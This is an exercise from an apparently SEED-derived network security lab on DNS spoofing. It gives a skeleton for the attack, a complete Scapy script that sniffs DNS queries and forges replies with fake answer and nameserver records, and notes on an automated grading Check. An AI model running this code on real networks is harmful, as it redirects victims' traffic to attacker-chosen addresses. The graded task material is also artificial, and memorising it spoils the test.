When a user types the name of a web site (a host name, such as `www.example.com`) in a web browser, the user's computer sends a DNS request to the local DNS server to resolve the IP address of the host name. Attackers can sniff the DNS request message, then immediately create a fake DNS response and send it back to the user machine. If the fake reply arrives earlier than the real reply, it is accepted by the user machine.

Write a program to launch such an attack. A code skeleton is provided in the following. The Guideline at the end of this task has an example showing how to create a DNS packet that includes various types of records. Detailed guidelines are provided in the SEED book.

```python
#!/usr/bin/env python3
from scapy.all import *
import sys

NS_NAME = "example.com"

def spoof_dns(pkt):
  if (DNS in pkt and NS_NAME in pkt[DNS].qd.qname.decode('utf-8')):
    print(pkt.sprintf("{DNS: %IP.src% --> %IP.dst%: %DNS.id%}"))

    ip = IP(...)           # Create an IP object
    udp = UDP(...)         # Create a UPD object
    Anssec = DNSRR(...)    # Create an answer record
    dns = DNS(...)         # Create a DNS object
    spoofpkt = ip/udp/dns  # Assemble the spoofed DNS packet
    send(spoofpkt)

myFilter = "..."    # Set the filter
pkt=sniff(iface='seednet', filter=myFilter, prn=spoof_dns)
```

While the attack program is running, on the user machine, you can run the `dig` command on behalf of the user. This command triggers the user machine to send out a DNS query to the local DNS server, which will eventually send out a DNS query to the authoritative name server of the `example.com` domain (if the cache does not contain the answer). If your attack is successful, you should be able to see your spoofed information in the reply. Compare your results obtained before and after the attack.

Before launching the attack, make sure that the cache in the local DNS server is cleaned. If the cache has the answer, the reply from the local DNS server will be faster than the one you spoofed, and your attack will not be able to succeed.

> **Differs from SEED:** SEED's `iface` is `br-43d947d991eb`; here it is `seednet`. SEED has a "potential issue": sniffing and spoofing in containers can be so slow that the spoofed packets arrive later than the real one, and SEED then slows the router's outgoing traffic with `tc qdisc add dev eth0 root netem delay 100ms`. This kernel has no `tc netem`, so there is no such command. Instead, the stand-in server of `example.com` (`10.8.0.23`) holds each answer back for 400 ms, so that your program, which needs about 150 ms in this emulated machine, can win the race. The other stand-in servers (the root and `com`) answer at once.

### Guideline

You need to use Scapy for several tasks in this lab. The following sample code shows how to sniff a DNS query and then spoof a DNS reply, which contains a record in the Answer section, two records in the Authority section and two records in the Additional section. The code is `dns_sniff_spoof.py`, in the `volumes` folder of your lab files.

```python
#!/usr/bin/env python3
from scapy.all import *

def spoof_dns(pkt):
  if (DNS in pkt and 'www.example.net' in pkt[DNS].qd.qname.decode('utf-8')):

    # Swap the source and destination IP address
    IPpkt = IP(dst=pkt[IP].src, src=pkt[IP].dst)

    # Swap the source and destination port number
    UDPpkt = UDP(dport=pkt[UDP].sport, sport=53)

    # The Answer Section
    Anssec = DNSRR(rrname=pkt[DNS].qd.qname, type='A',
                 ttl=259200, rdata='10.0.2.5')

    # The Authority Section
    NSsec1 = DNSRR(rrname='example.net', type='NS',
                   ttl=259200, rdata='ns1.example.net')
    NSsec2 = DNSRR(rrname='example.net', type='NS',
                   ttl=259200, rdata='ns2.example.net')

    # The Additional Section
    Addsec1 = DNSRR(rrname='ns1.example.net', type='A',
                    ttl=259200, rdata='1.2.3.4')
    Addsec2 = DNSRR(rrname='ns2.example.net', type='A',
                    ttl=259200, rdata='5.6.7.8')

    # Construct the DNS packet
    DNSpkt = DNS(id=pkt[DNS].id, qd=pkt[DNS].qd, aa=1, rd=0, qr=1,  # (1)
                 qdcount=1, ancount=1, nscount=2, arcount=2,
                 an=Anssec, ns=NSsec1/NSsec2, ar=Addsec1/Addsec2)

    # Construct the entire IP packet and send it out
    spoofpkt = IPpkt/UDPpkt/DNSpkt
    send(spoofpkt)

# Sniff UDP query packets and invoke spoof_dns().
f = 'udp and dst port 53'
pkt = sniff(iface='seednet', filter=f, prn=spoof_dns)               # (2)
```

The interface name in line (2) is `seednet`. Line (1) constructs the DNS payload, including the DNS header and data. Each field of the DNS payload is explained in the following:

- `id`: Transaction ID; should be the same as that in the request.
- `qd`: Query Domain; should be the same as that in the request.
- `aa`: Authoritative answer (1 means that the answer contains an authoritative answer).
- `rd`: Recursion Desired (0 means to disable recursive queries).
- `qr`: Query Response bit (1 means response).
- `qdcount`: number of query domains.
- `ancount`: number of records in the Answer section.
- `nscount`: number of records in the Authority section.
- `arcount`: number of records in the Additional section.
- `an`: Answer section.
- `ns`: Authority section.
- `ar`: Additional section.

> **Check:** the Check sends a query for `www.example.com` from `user` to the local DNS server, `10.9.0.53`, and passes when the answer is an address that is not the real one, while your program runs. So keep your program running when you press Check. If the local server's cache already holds the answer, it replies from the cache, so the Check also asks for another name under `example.com`, which the real server does not have and the cache does not hold. For the Check to see the attack, `local-server` and `user` must be as the lab made them.
